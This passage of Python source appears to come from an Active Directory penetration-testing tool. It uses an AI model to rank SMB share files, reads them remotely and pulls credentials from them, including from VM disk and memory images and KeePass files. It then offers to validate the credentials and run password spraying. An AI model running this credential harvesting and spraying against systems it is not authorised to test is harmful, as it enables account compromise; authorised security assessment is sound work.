            f"user={marked_user} domain={marked_domain} source=active_domain_context"
        )

    print_info_debug(
        f"AI triage share-map context loaded: scope={scope} chars={len(mapping_json)}"
    )
    total_files = triage_service.count_total_file_entries(mapping_json=mapping_json)
    max_prompt_chars = _resolve_ai_triage_max_prompt_chars()
    try:
        prompt_chunks = triage_service.build_triage_prompt_chunks(
            domain=domain,
            search_scope=scope,
            mapping_json=mapping_json,
            max_prompt_chars=max_prompt_chars,
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_warning(
            "AI triage skipped: could not prepare a bounded share-map view for the model."
        )
        print_warning_debug(f"AI triage preflight failure: {type(exc).__name__}: {exc}")
        return False
    filtered_files = sum(chunk.file_entries for chunk in prompt_chunks)
    filtered_host_shares = sum(chunk.host_shares for chunk in prompt_chunks)
    print_info_debug(
        "AI triage preflight summary: "
        f"total_files={total_files} filtered_files={filtered_files} "
        f"chunks={len(prompt_chunks)} filtered_host_shares={filtered_host_shares} "
        f"max_prompt_chars={max_prompt_chars}"
    )
    if len(prompt_chunks) > 1:
        print_warning(
            "AI triage context exceeded the one-shot model budget. "
            f"Splitting the share map into {len(prompt_chunks)} filtered chunks."
        )
    print_info("Running AI triage on consolidated SMB share mapping...")
    prioritized_files: list[Any] = []
    seen_prioritized_keys: set[tuple[str, str, str]] = set()
    parse_statuses: list[str] = []
    triage_notes: list[str] = []
    stop_reasons: list[str] = []
    payload_present = False
    raw_priority_items = 0
    valid_priority_items = 0
    for chunk_index, chunk in enumerate(prompt_chunks, start=1):
        print_info_debug(
            "AI triage chunk dispatch: "
            f"index={chunk_index}/{len(prompt_chunks)} "
            f"label={chunk.chunk_label} file_entries={chunk.file_entries} "
            f"host_shares={chunk.host_shares} prompt_chars={chunk.prompt_chars}"
        )
        prompt = triage_service.build_triage_prompt(
            domain=domain,
            search_scope=scope,
            mapping_json=chunk.mapping_json,
        )
        response = ai_service.ask_once(prompt, allow_cli_actions=False)
        metadata = getattr(ai_service, "last_response_metadata", {}) or {}
        prompt_est_tokens = metadata.get("request_prompt_estimated_tokens")
        if isinstance(prompt_est_tokens, int):
            print_info_debug(
                "AI triage prompt estimated tokens="
                f"{prompt_est_tokens} for scope={scope} chunk={chunk.chunk_label}."
            )
            if prompt_est_tokens >= 70000:
                print_warning(
                    "AI triage context is very large and model output quality may degrade "
                    "(for example, malformed or empty JSON responses)."
                )
        triage_parse = triage_service.parse_triage_response(response_text=response)
        parse_statuses.append(triage_parse.parse_status)
        payload_present = payload_present or triage_parse.payload_present
        raw_priority_items += triage_parse.raw_priority_items
        valid_priority_items += triage_parse.valid_priority_items
        if triage_parse.stop_reason:
            stop_reasons.append(triage_parse.stop_reason)
        triage_notes.extend(triage_parse.notes)
        for candidate in triage_parse.prioritized_files:
            key = (
                str(candidate.host).strip().lower(),
                str(candidate.share).strip().lower(),
                str(candidate.path).strip().lower(),
            )
            if key in seen_prioritized_keys:
                continue
            seen_prioritized_keys.add(key)
            prioritized_files.append(candidate)

    size_index = triage_service.build_file_size_index(mapping_json=mapping_json)
    if allowed_share_pairs:
        before_count = len(prioritized_files)
        prioritized_files = triage_service.filter_priority_files_by_allowed_shares(
            prioritized_files=prioritized_files,
            allowed_share_pairs=allowed_share_pairs,
        )
        dropped = before_count - len(prioritized_files)
        if dropped > 0:
            print_info_debug(
                "AI prioritized files filtered by principal share permissions: "
                f"dropped={dropped} kept={len(prioritized_files)}"
            )
    _render_ai_triage_prioritization_summary(
        shell,
        prioritized_files=prioritized_files,
        total_files=total_files,
    )

    if not prioritized_files:
        print_warning(
            "AI triage did not return a valid priority_files list. "
            "Skipping per-file analysis."
        )
        print_info_debug(
            "AI triage parse diagnostics: "
            f"status={','.join(parse_statuses) or 'none'} "
            f"payload_present={payload_present} "
            f"raw_priority_items={raw_priority_items} "
            f"valid_priority_items={valid_priority_items}"
        )
        for stop_reason in stop_reasons:
            marked_stop_reason = mark_sensitive(stop_reason, "text")
            print_info_debug(f"AI triage stop_reason: {marked_stop_reason}")
        for note in triage_notes:
            marked_note = mark_sensitive(note, "text")
            print_info_debug(f"AI triage note: {marked_note}")
        return False

    read_mode_label = "SMB byte-stream reads"
    if not _prompt_events.ask_as("smb.run_post_mapping_ai_triage", Confirm.ask)(
        f"Do you want AI to inspect these prioritized files using {read_mode_label}?",
        default=True,
    ):
        print_info("AI prioritized file inspection cancelled by user.")
        return True

    _run_ai_prioritized_file_analysis(
        shell,
        domain=domain,
        scope=scope,
        triage_service=triage_service,
        ai_service=ai_service,
        prioritized_files=prioritized_files,
        size_index=size_index,
        read_username=read_username,
        read_password=explicit_password if effective_username else None,
        read_domain=domain if effective_username else None,
        read_backend=read_backend,
        report_root_abs=os.path.join(
            os.path.dirname(aggregate_map_abs), "ai_prioritized"
        ),
    )
    return True


def _render_ai_triage_prioritization_summary(
    shell: Any,
    *,
    prioritized_files: list[Any],
    total_files: int,
) -> None:
    """Render AI prioritization summary after share-map triage."""
    selected = len(prioritized_files)
    print_info(
        f"AI triage selected {selected} prioritized file(s) out of {total_files} "
        "total mapped file(s)."
    )
    if not prioritized_files:
        return

    table = Table(
        title="[bold cyan]AI Prioritized SMB Files[/bold cyan]",
        header_style="bold magenta",
        box=rich.box.SIMPLE_HEAVY,
    )
    table.add_column("#", style="cyan", justify="right")
    table.add_column("Host", style="cyan")
    table.add_column("Share", style="magenta")
    table.add_column("Path", style="yellow")
    table.add_column("Why", style="green")

    for idx, candidate in enumerate(prioritized_files, start=1):
        host = mark_sensitive(str(getattr(candidate, "host", "")), "hostname")
        share = mark_sensitive(str(getattr(candidate, "share", "")), "service")
        path = mark_sensitive(str(getattr(candidate, "path", "")), "path")
        why = str(getattr(candidate, "why", "") or "").strip()
        if len(why) > 120:
            why = why[:117] + "..."
        table.add_row(str(idx), host, share, path, why or "-")

    print_panel_with_table(table, border_style=BRAND_COLORS["info"])


def _run_ai_prioritized_file_analysis(
    shell: Any,
    *,
    domain: str,
    scope: str,
    triage_service: Any,
    ai_service: Any,
    prioritized_files: list[Any],
    size_index: dict[tuple[str, str, str], Any],
    read_username: str | None = None,
    read_password: str | None = None,
    read_domain: str | None = None,
    read_backend: str = "smb_aiosmb",
    report_root_abs: str | None = None,
) -> None:
    """Analyze prioritized SMB files with AI, reading them through aiosmb."""
    from adscan_internal.services.file_byte_reader_service import (
        SMBFileByteReaderService,
    )
    from adscan_internal.services.share_file_analysis_pipeline_service import (
        ShareFileAnalysisPipelineService,
    )
    from adscan_internal.services.share_file_analyzer_service import (
        ShareFileAnalyzerService,
    )
    from adscan_internal.services.share_file_content_extraction_service import (
        ShareFileContentExtractionService,
    )
    from adscan_internal.services.share_credential_provenance_service import (
        ShareCredentialProvenanceService,
    )
    from adscan_internal.services.vm_artifact_service import classify_vm_artifact

    reader_service = SMBFileByteReaderService()
    provenance_service = ShareCredentialProvenanceService()
    pipeline_service = ShareFileAnalysisPipelineService(
        analyzer_service=ShareFileAnalyzerService(
            command_executor=getattr(shell, "run_command", None),
            pypykatz_path=getattr(shell, "pypykatz_path", None),
        ),
        extraction_service=ShareFileContentExtractionService(),
    )
    max_bytes = _resolve_ai_file_read_max_bytes()
    read_failures = 0
    analyzed = 0
    deterministic_handled = 0
    deterministic_findings = 0
    flagged_files = 0
    flagged_credentials = 0
    skipped_oversized = 0
    forced_oversized = 0
    oversized_rows: list[tuple[str, str, str, str, str]] = []
    review_candidate_paths: list[str] = []
    continue_after_findings: bool | None = None

    for idx, candidate in enumerate(prioritized_files, start=1):
        host = str(getattr(candidate, "host", "")).strip()
        share = str(getattr(candidate, "share", "")).strip()
        path = str(getattr(candidate, "path", "")).strip()
        is_zip_candidate = _is_zip_path(path)
        if not host or not share or not path:
            read_failures += 1
            print_warning_debug(
                "Skipping invalid prioritized file candidate: "
                f"host={host!r} share={share!r} path={path!r}"
            )
            continue

        size_key = (host.lower(), share.lower(), path.lower())
        size_info = size_index.get(size_key)
        known_size_bytes = getattr(size_info, "size_bytes", None)
        known_size_text = str(getattr(size_info, "size_text", "") or "").strip()

        # VM disk artifacts: extract credentials OFFLINE without reading the multi-GB
        # image through the byte/oversized path. Inserted before the oversized gate so
        # a large disk is not skipped. The image is read sparsely over SMB.
        # Gated on classify_vm_artifact -> zero effect on non-VM files.
        vm_artifact_kind = classify_vm_artifact(path)
        if vm_artifact_kind in ("disk", "memory"):
            marked_host = mark_sensitive(host, "hostname")
            marked_share = mark_sensitive(share, "service")
            marked_path = mark_sensitive(path, "path")
            kind_label = "VM disk artifact" if vm_artifact_kind == "disk" else "VM memory image"
            print_info(
                f"[{idx}/{len(prioritized_files)}] {kind_label} {marked_path} on "
                f"{marked_host}/{marked_share} — offline credential extraction"
            )
            from adscan_internal.services.vm_artifact_service import VMArtifactService

            vm_service = VMArtifactService()
            if vm_artifact_kind == "memory":
                # Memory images are carved with Volatility 3 on a local copy,
                # fetched in full over one persistent SMB session (broad random
                # access, so a sparse read gains nothing).
                extraction = vm_service.extract_from_smb_memory(
                    shell=shell,
                    domain=domain,
                    host=host,
                    share=share,
                    source_path=path,
                )
            else:
                # size=None → extract_from_smb_disk auto-resolves the exact size via a
                # native aiosmb stat, then sparse-reads (or reconstructs a chain).
                extraction = vm_service.extract_from_smb_disk(
                    shell=shell,
                    domain=domain,
                    host=host,
                    share=share,
                    source_path=path,
                    size=known_size_bytes if isinstance(known_size_bytes, int) and known_size_bytes > 0 else None,
                )
            # DCSync-style (DC snapshot) / Backup-Operators-style (member server)
            # persistence + selector + premium UX lives in the dedicated handler.
            from adscan_internal.cli.vm_artifact_credentials import (
                persist_vm_disk_credentials,
            )

            persist_result = persist_vm_disk_credentials(
                shell, domain=domain, host=host, source_label=path, extraction=extraction
            )
            if persist_result.stored:
                deterministic_handled += 1
                deterministic_findings += persist_result.stored
                flagged_files += 1
                flagged_credentials += persist_result.stored
                if continue_after_findings is None:
                    continue_after_findings = _confirm_continue_after_findings(shell=shell)
                if continue_after_findings is False:
                    print_info(
                        "Stopping prioritized file analysis after credential findings "
                        "by user choice."
                    )
                    break
            else:
                review_candidate_paths.append(f"{host}/{share}{path}")
            continue

        per_file_max_bytes = max_bytes
        # A ZIP larger than the read limit is not truncated: its deterministic
        # analysis reads the central directory and the members it needs over SMB
        # (a seekable remote file), and only the AI extraction gets the prefix.
        remote_zip = bool(
            is_zip_candidate and isinstance(known_size_bytes, int) and known_size_bytes > max_bytes
        )
        if remote_zip:
            print_info_verbose(
                f"Reading the ZIP {mark_sensitive(path, 'path')} in ranges: its directory "
                "and the members the analysis needs."
            )
        elif isinstance(known_size_bytes, int) and known_size_bytes > max_bytes:
            marked_path = mark_sensitive(path, "path")
            marked_host = mark_sensitive(host, "hostname")
            marked_share = mark_sensitive(share, "service")
            limit_text = _format_size_human(max_bytes)
            file_size_text = known_size_text or f"{known_size_bytes} B"
            print_warning(
                "Prioritized file exceeds configured read limit: "
                f"{marked_host}/{marked_share}:{marked_path} "
                f"(size={file_size_text}, limit={limit_text})."
            )
            analyze_anyway = _prompt_events.ask_as("smb.run_ai_prioritized_file_analysis", Confirm.ask)(
                (
                    "Analyze this oversized file anyway? "
                    f"(size={file_size_text}, capped_read_limit={limit_text})"
                ),
                default=False,
            )
            print_info_debug(
                "AI oversized file decision: "
                f"host={marked_host} share={marked_share} path={marked_path} "
                f"size={file_size_text} limit={limit_text} "
                f"analyze_anyway={analyze_anyway}"
            )
            if not analyze_anyway:
                skipped_oversized += 1
                oversized_rows.append(
                    (
                        host,
                        share,
                        path,
                        file_size_text,
                        limit_text,
                    )
                )
                continue
            forced_oversized += 1
            print_info(
                f"Continuing with capped analysis for oversized file {marked_path} "
                f"(max read {limit_text})."
            )

        marked_host = mark_sensitive(host, "hostname")
        marked_share = mark_sensitive(share, "service")
        marked_path = mark_sensitive(path, "path")
        print_info(
            f"[{idx}/{len(prioritized_files)}] AI reading {marked_path} "
            f"on {marked_host}/{marked_share}"
        )

        per_file_backend = read_backend
        read_result = reader_service.read_file_bytes(
            shell=shell,
            domain=domain,
            host=host,
            share=share,
            source_path=path,
            max_bytes=per_file_max_bytes,
            timeout_seconds=120 if per_file_max_bytes > max_bytes else 30,
            auth_username=read_username,
            auth_password=read_password,
            auth_domain=read_domain,
        )
        if read_result is None:
            continue
        print_info_debug(
            "AI file read result: "
            f"host={marked_host} share={marked_share} path={marked_path} "
            f"backend={per_file_backend} "
            f"requested_max_bytes={per_file_max_bytes} "
            f"received_bytes={len(read_result.data)} "
            f"truncated={read_result.truncated} success={read_result.success}"
        )
        if not read_result.success:
            read_failures += 1
            print_warning(f"Could not read {marked_path} over SMB.")
            auth_user_marked = mark_sensitive(
                read_result.auth_username or "unknown",
                "user",
            )
            auth_domain_marked = mark_sensitive(
                read_result.auth_domain or domain,
                "domain",
            )
            normalized_path_marked = mark_sensitive(
                read_result.normalized_path or path,
                "path",
            )
            print_warning_debug(
                "SMB byte read failure: "
                f"host={marked_host} share={marked_share} path={marked_path} "
                f"normalized_path={normalized_path_marked} "
                f"auth_user={auth_user_marked} auth_domain={auth_domain_marked} "
                f"auth_mode={read_result.auth_mode or 'unknown'} "
                f"status={read_result.status_code or '-'} "
                f"error={read_result.error_message or 'unknown'}"
            )
            continue

        if read_result.truncated:
            print_warning(
                f"File {marked_path} was truncated to "
                f"{_format_size_human(per_file_max_bytes)} for AI analysis."
            )
            if is_zip_candidate and not remote_zip:
                print_warning_debug(
                    "Truncated ZIP stream detected: deterministic ZIP->DMP analyzers "
                    "may not execute (pypykatz path likely skipped)."
                )

        pipeline_result = _analyze_prioritized_file(
            shell=shell,
            pipeline_service=pipeline_service,
            reader_service=reader_service,
            remote_zip=remote_zip,
            domain=domain,
            scope=scope,
            candidate=candidate,
            host=host,
            share=share,
            path=path,
            read_result=read_result,
            max_bytes=per_file_max_bytes,
            triage_service=triage_service,
            ai_service=ai_service,
            auth_username=read_username,
            auth_password=read_password,
            auth_domain=read_domain,
        )
        if pipeline_result.deterministic_handled:
            deterministic_handled += 1
            for note in pipeline_result.deterministic_notes:
                print_info_debug(
                    "Deterministic analyzer note for "
                    f"{marked_host}/{marked_share}:{marked_path}: {note}"
                )
            if pipeline_result.deterministic_summary:
                print_info(
                    "Deterministic summary for "
                    f"{marked_path}: {pipeline_result.deterministic_summary}"
                )
            if pipeline_result.deterministic_findings:
                keepass_findings = [
                    finding
                    for finding in pipeline_result.deterministic_findings
                    if str(getattr(finding, "credential_type", "") or "")
                    .strip()
                    .lower()
                    == "keepass_artifact"
                ]
                if keepass_findings:
                    persisted_artifact = _persist_prioritized_artifact_bytes(
                        shell=shell,
                        domain=domain,
                        candidate=candidate,
                        file_bytes=read_result.data,
                    )
                    try:
                        extracted_entries = int(
                            shell._process_keepass_artifact(
                                domain,
                                persisted_artifact,
                                [host] if host else None,
                                [share] if share else None,
                                read_username,
                            )
                            or 0
                        )
                    except Exception as exc:  # noqa: BLE001
                        telemetry.capture_exception(exc)
                        print_exception(exception=exc)
                        extracted_entries = 0
                        print_warning(
                            f"Could not process KeePass artifact {marked_path} deterministically."
                        )
                        print_warning_debug(
                            "Deterministic KeePass artifact handling failed: "
                            f"host={marked_host} share={marked_share} path={marked_path} "
                            f"error={type(exc).__name__}: {exc}"
                        )
                    finding_count = max(1, extracted_entries)
                    deterministic_findings += finding_count
                    flagged_files += 1
                    flagged_credentials += finding_count
                    continue
                finding_count = len(pipeline_result.deterministic_findings)
                deterministic_findings += finding_count
                flagged_files += 1
                flagged_credentials += finding_count
                _render_file_credentials_table(
                    shell,
                    candidate=candidate,
                    findings=pipeline_result.deterministic_findings,
                    source_label="Deterministic",
                )
                if not _handle_prioritized_findings_actions(
                    shell=shell,
                    domain=domain,
                    candidate=candidate,
                    findings=pipeline_result.deterministic_findings,
                    auth_username=read_username,
                    provenance_service=provenance_service,
                ):
                    continue_after_findings = False
                if continue_after_findings is None:
                    continue_after_findings = _confirm_continue_after_findings(
                        shell=shell,
                    )
                if continue_after_findings is False:
                    print_info(
                        "Stopping prioritized file analysis after credential findings "
                        "by user choice."
                    )
                    break
            else:
                review_candidate_paths.append(f"{host}/{share}{path}")
        if pipeline_result.error_message:
            read_failures += 1
            print_warning(
                f"Could not extract readable content from {marked_path} for AI analysis."
            )
            print_warning_debug(
                "AI extraction failure: "
                f"host={marked_host} share={marked_share} path={marked_path} "
                f"error={pipeline_result.error_message}"
            )
            continue

        if pipeline_result.ai_attempted:
            analyzed += 1
            print_info_debug(
                "AI content extraction completed: "
                f"host={marked_host} share={marked_share} path={marked_path} "
                f"mode={pipeline_result.extraction_mode} "
                f"content_chars={pipeline_result.extraction_chars} "
                f"notes={len(pipeline_result.extraction_notes)}"
            )
            for note in pipeline_result.extraction_notes:
                print_info_debug(
                    "AI extraction note for "
                    f"{marked_host}/{marked_share}:{marked_path}: {note}"
                )
            if pipeline_result.ai_summary:
                print_info(
                    f"AI summary for {marked_path}: {pipeline_result.ai_summary}"
                )

            if pipeline_result.ai_findings:
                flagged_files += 1
                flagged_credentials += len(pipeline_result.ai_findings)
                _render_file_credentials_table(
                    shell,
                    candidate=candidate,
                    findings=pipeline_result.ai_findings,
                    source_label="AI",
                )
                if not _handle_prioritized_findings_actions(
                    shell=shell,
                    domain=domain,
                    candidate=candidate,
                    findings=pipeline_result.ai_findings,
                    auth_username=read_username,
                    provenance_service=provenance_service,
                ):
                    continue_after_findings = False
                if continue_after_findings is None:
                    continue_after_findings = _confirm_continue_after_findings(
                        shell=shell,
                    )
                if continue_after_findings is False:
                    print_info(
                        "Stopping prioritized file analysis after credential findings "
                        "by user choice."
                    )
                    break
            else:
                review_candidate_paths.append(f"{host}/{share}{path}")
                print_info_debug(
                    "AI file analysis returned no credential-like findings for "
                    f"{host}/{share}:{path}."
                )
        elif not pipeline_result.deterministic_handled:
            read_failures += 1
            print_info_debug(
                "File analysis pipeline produced no deterministic or AI result for "
                f"{host}/{share}:{path}."
            )

    print_panel(
        (
            f"AI prioritized analysis completed.\n"
            f"- read_backend={read_backend}\n"
            f"- prioritized_files={len(prioritized_files)}\n"
            f"- analyzed={analyzed}\n"
            f"- deterministic_handled={deterministic_handled}\n"
            f"- deterministic_findings={deterministic_findings}\n"
            f"- read_failures={read_failures}\n"
            f"- files_with_findings={flagged_files}\n"
            f"- credential_like_findings={flagged_credentials}\n"
            f"- skipped_oversized={skipped_oversized}\n"
            f"- forced_oversized={forced_oversized}"
        ),
        title="[bold]SMB AI File Analysis[/bold]",
        border_style="cyan",
        padding=(0, 1),
    )
    if oversized_rows:
        _render_ai_oversized_skips_table(rows=oversized_rows)
    if flagged_files == 0 and review_candidate_paths:
        render_no_extracted_findings_preview(
            loot_dir="",
            loot_rel="",
            analyzed_count=len(review_candidate_paths),
            category="mixed",
            phase_label="AI prioritized file analysis",
            candidate_paths=review_candidate_paths,
            report_root_abs=report_root_abs,
            scope_label="AI prioritized SMB files",
            preview_limit=5,
        )


def _render_file_credentials_table(
    shell: Any,
    *,
    candidate: Any,
    findings: list[Any],
    source_label: str,
) -> None:
    """Render credential-like findings for one SMB file."""
    source = str(source_label or "AI").strip() or "AI"
    table = Table(
        title=f"[bold red]{source} Credential-like Findings[/bold red]",
        header_style="bold red",
        box=rich.box.SIMPLE_HEAVY,
    )
    table.add_column("Type", style="cyan")
    table.add_column("Username", style="magenta")
    table.add_column("Secret", style="green")
    table.add_column("Confidence", style="yellow")
    table.add_column("Evidence", style="white")

    host = mark_sensitive(str(getattr(candidate, "host", "")), "hostname")
    share = mark_sensitive(str(getattr(candidate, "share", "")), "service")
    path = mark_sensitive(str(getattr(candidate, "path", "")), "path")
    print_warning(
        f"{source} flagged potential credential findings in {host}/{share}:{path}"
    )

    for finding in findings:
        cred_type = str(getattr(finding, "credential_type", "") or "").strip() or "-"
        username = mark_sensitive(
            str(getattr(finding, "username", "") or "").strip() or "-",
            "user",
        )
        secret = mark_sensitive(
            str(getattr(finding, "secret", "") or "").strip() or "-",
            "password",
        )
        confidence = str(getattr(finding, "confidence", "") or "").strip() or "-"
        evidence = mark_sensitive(
            str(getattr(finding, "evidence", "") or "").strip() or "-",
            "text",
        )
        if len(evidence) > 140:
            evidence = evidence[:137] + "..."
        table.add_row(cred_type, username, secret, confidence, evidence)

    print_panel_with_table(table, border_style=BRAND_COLORS["warning"])


def _resolve_ai_file_read_max_bytes() -> int:
    """Resolve maximum bytes per remote SMB file read for AI analysis."""
    raw = os.getenv("ADSCAN_AI_SHARE_FILE_MAX_BYTES", "10485760").strip()
    try:
        value = int(raw)
    except ValueError:
        return 10485760
    return max(65536, min(value, 10 * 1024 * 1024))


def _resolve_ai_triage_max_prompt_chars() -> int:
    """Return safe max prompt size for one Codex app-server triage request."""
    raw = os.getenv("ADSCAN_AI_TRIAGE_MAX_PROMPT_CHARS", "1000000").strip()
    try:
        value = int(raw)
    except ValueError:
        return 1_000_000
    return max(65536, min(value, 1_048_576))


def _confirm_continue_after_findings(*, shell: Any) -> bool:
    """Ask once whether prioritized analysis should continue after findings."""
    default_continue = policy_settings.runs_full_assessment(shell)
    return _prompt_events.ask_as("smb.confirm_continue_after_findings", Confirm.ask)(
        "Credential-like findings detected. Continue analyzing remaining prioritized files?",
        default=default_continue,
    )


def _handle_prioritized_findings_actions(
    *,
    shell: Any,
    domain: str,
    candidate: Any,
    findings: list[Any],
    auth_username: str | None = None,
    provenance_service: Any | None = None,
) -> bool:
    """Offer follow-up actions for findings and return True when analysis may continue."""
    if not findings:
        return True

    host = str(getattr(candidate, "host", "") or "").strip()
    share = str(getattr(candidate, "share", "") or "").strip()
    path = str(getattr(candidate, "path", "") or "").strip()

    credential_candidates: list[tuple[str, str, str]] = []
    seen_credential_candidates: set[tuple[str, str]] = set()
    spray_candidates: list[str] = []
    seen_spray_candidates: set[str] = set()
    from adscan_internal.services.content_secret_candidate_guard import (  # noqa: PLC0415
        looks_like_nonpassword_content_token,
        names_an_account_not_a_password,
    )
    from adscan_internal.cli.creds import known_domain_account_names  # noqa: PLC0415

    known_accounts: set[str] | None = None

    for finding in findings:
        username = str(getattr(finding, "username", "") or "").strip()
        secret = str(getattr(finding, "secret", "") or "").strip()
        cred_type = str(getattr(finding, "credential_type", "") or "").strip() or "-"
        if not secret or secret == "-":
            continue
        # A token with the shape of a command switch (``/user:...``), a bare
        # ``DOMAIN\user`` principal, or binary content read as text is not a
        # password: never store it and never spray it (lockout risk).
        if looks_like_nonpassword_content_token(secret):
            continue
        if username and username != "-":
            key = (username, secret)
            if key not in seen_credential_candidates:
                credential_candidates.append((cred_type, username, secret))
                seen_credential_candidates.add(key)
            continue
        if callable(getattr(shell, "is_hash", None)) and shell.is_hash(secret):
            continue
        # An account NAME the file states (``account: svc_app``) or one the
        # domain already holds is never sprayed as a password.
        if known_accounts is None:
            known_accounts = known_domain_account_names(shell, domain)
        if names_an_account_not_a_password(
            secret,
            context_line=str(getattr(finding, "evidence", "") or ""),
            known_accounts=known_accounts,
        ):
            continue
        if secret not in seen_spray_candidates:
            spray_candidates.append(secret)
            seen_spray_candidates.add(secret)

    if credential_candidates:
        action_options = [
            "Validate and store all username+credential findings",
            "Validate and store one selected finding",
            "Skip validation for now",
        ]
        selected_action = _select_action_index(
            shell=shell,
            title="Choose how to handle discovered credentials:",
            options=action_options,
            default_idx=0,
        )
        if selected_action is None:
            selected_action = 2
        selected_rows = credential_candidates
        if selected_action == 1:
            row_options = [
                f"{username} ({cred_type})"
                for cred_type, username, _ in credential_candidates
            ]
            selected_row = _select_action_index(
                shell=shell,
                title="Select one finding to validate and store:",
                options=row_options,
                default_idx=0,
            )
            if selected_row is None:
                selected_rows = []
            else:
                selected_rows = [credential_candidates[selected_row]]
        elif selected_action == 2:
            selected_rows = []

        for cred_type, username, secret in selected_rows:
            marked_user = mark_sensitive(username, "user")
            marked_type = mark_sensitive(cred_type, "text")
            print_info(
                f"Validating/storing discovered credential for {marked_user} "
                f"(type={marked_type})."
            )
            source_steps = []
            if provenance_service is not None:
                from adscan_internal.services.share_credential_provenance_service import (
                    resolve_ambient_share_read_provenance,
                )

                # AI-triage shares the same producer surface as the deterministic
                # share-secret hunt (both reachable from run_null_shares /
                # run_guest_shares) — fold the ambient credential-less scope in the
                # same way, or a guest/null-bind AI finding is silently attributed
                # to "share_spidering" (authenticated).
                (
                    effective_origin,
                    reached_via,
                    ambient_perspective,
                ) = resolve_ambient_share_read_provenance(
                    "share_spidering",
                    reader_username=auth_username,
                    shell=shell,
                    domain=domain,
                )

                source_steps = provenance_service.build_credential_source_steps(
                    relation="PasswordInShare",
                    edge_type="share_password",
                    source="share_ai_triage",
                    secret=secret,
                    hosts=[host] if host else None,
                    shares=[share] if share else None,
                    artifact=path or None,
                    origin=effective_origin,
                    # Consistent with the unauth path: the edge source is the measured
                    # read-capable set for the share when one exists. Thread the
                    # workspace + share so the resolver fires; pass auth_username so the
                    # no-read-set fallback sources from the user that actually read the
                    # file (direct proof), not generic Authenticated Users (Task 1.7).
                    shell=shell,
                    domain=domain,
                    share=share or None,
                    auth_username=auth_username,
                    perspective=ambient_perspective,
                    reached_via=reached_via,
                )
            try:
                shell.add_credential(
                    domain,
                    username,
                    secret,
                    source_steps=source_steps,
                    prompt_for_user_privs_after=False,
                    credential_origin="passwordinshares",
                )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_warning(
                    "Could not validate/store one discovered credential. "
                    "Continuing with remaining findings."
                )
                print_exception(exception=exc)

    # A secret found with no username is a candidate password whose owner is
    # unknown: spraying it is ``step:passwordspray``. With that check off nothing
    # is asked (no selection, no question) and nothing is sent.
    from adscan_internal.rich_output import confirm_ask  # noqa: PLC0415
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_check_runner,
    )

    def _candidate_source_context() -> dict[str, object] | None:
        if provenance_service is None:
            return None
        from adscan_internal.services.share_credential_provenance_service import (  # noqa: PLC0415
            resolve_ambient_share_read_provenance,
        )

        # A guest/null-bind read must not be silently attributed to
        # "share_spidering" (authenticated) once the candidate is attributed
        # to specific accounts.
        _, reached_via, _ = resolve_ambient_share_read_provenance(
            "share_spidering",
            reader_username=auth_username,
            shell=shell,
            domain=domain,
        )
        return provenance_service.build_source_context(
            hosts=[host] if host else None,
            shares=[share] if share else None,
            artifact=path or None,
            auth_username=auth_username,
            origin="share_spidering",
            reached_via=reached_via,
        )

    if spray_candidates and domain in getattr(shell, "domains", []):
        # Sends nothing, so neither the scan policy's spray check nor the
        # question below gates it: every candidate is compared offline with the
        # credentials already held, and a match is recorded with this file as
        # its source.
        try:
            from adscan_internal.cli.spraying import check_candidates_offline  # noqa: PLC0415

            check_candidates_offline(
                shell,
                domain,
                list(spray_candidates),
                source_context=_candidate_source_context(),
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)

    if (
        spray_candidates
        and domain in getattr(shell, "domains", [])
        and gate_check_runner(shell, "step:passwordspray", surface="spray")
    ):
        spray_secret = spray_candidates[0]
        if len(spray_candidates) > 1:
            idx = _select_action_index(
                shell=shell,
                title="Select one secret to use for password spraying:",
                options=[_safe_secret_preview(value) for value in spray_candidates],
                default_idx=0,
            )
            if idx is not None:
                spray_secret = spray_candidates[idx]
        if _prompt_events.ask_as("smb.handle_prioritized_findings_actions", confirm_ask)(
            "Run password spraying using selected secret without associated username?",
            default=False,
        ):
            source_context = _candidate_source_context()
            try:
                shell.spraying_with_password(
                    domain,
                    spray_secret,
                    check_id="step:passwordspray",
                    source_context=source_context,
                )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_warning("Password spraying from discovered secret failed.")
                print_exception(exception=exc)
    return True


def _persist_prioritized_artifact_bytes(
    *,
    shell: Any,
    domain: str,
    candidate: Any,
    file_bytes: bytes,
) -> str:
    """Persist AI-prioritized artifact bytes to a workspace-scoped path."""
    host = str(getattr(candidate, "host", "") or "").strip() or "unknown_host"
    share = str(getattr(candidate, "share", "") or "").strip() or "unknown_share"
    remote_path = str(getattr(candidate, "path", "") or "").strip()
    filename = Path(remote_path or "artifact.bin").name or "artifact.bin"
    workspace_cwd = shell._get_workspace_cwd()
    artifact_root = domain_path(
        workspace_cwd,
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "ai_prioritized_artifacts",
        _slugify_token(host),
        _slugify_token(share),
    )
    os.makedirs(artifact_root, exist_ok=True)
    target_path = os.path.join(artifact_root, filename)
    with open(target_path, "wb") as handle:
        handle.write(file_bytes)
    print_info_debug(
        "Persisted prioritized SMB artifact bytes: "
        f"path={mark_sensitive(target_path, 'path')}"
    )
    return target_path


def _select_action_index(
    *,
    shell: Any,
    title: str,
    options: list[str],
    default_idx: int = 0,
) -> int | None:
    """Select one option with questionary helper when available."""
    if not options:
        return None
    selector = getattr(shell, "_questionary_select", None)
    if callable(selector):
        try:
            return _prompt_events.ask_as("smb.select_action_index", selector)(title, options, default_idx)
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_warning_debug(
                "Questionary selector failed in prioritized findings action flow."
            )
    return default_idx


def _safe_secret_preview(value: str) -> str:
    """Return a masked preview string for interactive secret selection."""
    text = str(value or "").strip()
    if not text:
        return "-"
    preview = text if len(text) <= 8 else f"{text[:4]}...{text[-4:]}"
    return str(mark_sensitive(preview, "password"))


def _analyze_prioritized_file(
    *,
    shell: Any,
    pipeline_service: Any,
    reader_service: Any,
    remote_zip: bool,
    domain: str,
    scope: str,
    candidate: Any,
    host: str,
    share: str,
    path: str,
    read_result: Any,
    max_bytes: int,
    triage_service: Any,
    ai_service: Any,
    auth_username: str | None,
    auth_password: str | None,
    auth_domain: str | None,
) -> Any:
    """Analyse one prioritized file; a ZIP above the read limit is read in ranges.

